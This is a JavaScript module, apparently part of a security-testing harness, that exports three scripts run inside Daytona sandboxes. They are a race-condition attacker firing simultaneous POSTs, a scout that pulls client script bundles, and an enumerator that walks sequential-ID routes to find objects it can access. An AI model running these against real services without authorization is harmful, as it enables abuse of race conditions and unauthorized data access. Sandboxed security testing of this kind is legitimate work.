// Plain-JS agent scripts uploaded into Daytona sandboxes (Node 18+ there; only global fetch).
// Each prints ONE JSON line on stdout.

/** Race attacker: wait until START_AT, then fire N identical POSTs at once. */
export const RACE = `
const { URL, TOKEN, START_AT, N = '6', API_PATH, BODY, IDX = '0' } = process.env;
const h = { 'content-type': 'application/json', ...(TOKEN ? { 'X-Daytona-Preview-Token': TOKEN } : {}) };
const wait = Number(START_AT) - Date.now();
if (wait > 0) await new Promise((r) => setTimeout(r, wait));
const t0 = Date.now();
const rs = await Promise.all(Array.from({ length: Number(N) }, (_, i) => {
  const body = BODY.replaceAll('{{i}}', String(Number(IDX) * Number(N) + i));
  return fetch(URL + API_PATH, { method: 'POST', headers: h, body }).then(async (r) => ({ s: r.status, b: (await r.text()).slice(0, 200) }), (e) => ({ s: 0, b: String(e) }));
}));
console.log(JSON.stringify({ idx: Number(IDX), firedAt: t0, ms: Date.now() - t0, statuses: rs.map((r) => r.s), sample: rs[0]?.b }));
`;

/** Scout: pull the client bundle(s) and the HTML, list script srcs. */
export const SCOUT = `
const { URL, TOKEN } = process.env;
const h = TOKEN ? { 'X-Daytona-Preview-Token': TOKEN } : {};
const html = await (await fetch(URL + '/', { headers: h })).text();
const srcs = [...html.matchAll(/<script[^>]+src="([^"]+)"/g)].map((m) => m[1]);
const bundles = {};
for (const s of srcs.slice(0, 5)) bundles[s] = (await (await fetch(new globalThis.URL(s, URL + '/'), { headers: h })).text()).slice(0, 20000);
console.log(JSON.stringify({ srcs, bundles }));
`;

/** Enumerator: walk a sequential-ID route FROM..TO. */
export const ENUM = `
const { URL, TOKEN, ROUTE, FROM = '1', TO = '40' } = process.env;
const h = TOKEN ? { 'X-Daytona-Preview-Token': TOKEN } : {};
const hits = [];
for (let id = Number(FROM); id <= Number(TO); id++) {
  const r = await fetch(URL + ROUTE.replace(':id', id), { headers: h });
  if (r.ok) hits.push({ id, body: (await r.text()).slice(0, 400) });
}
console.log(JSON.stringify({ tried: Number(TO) - Number(FROM) + 1, hits }));
`;
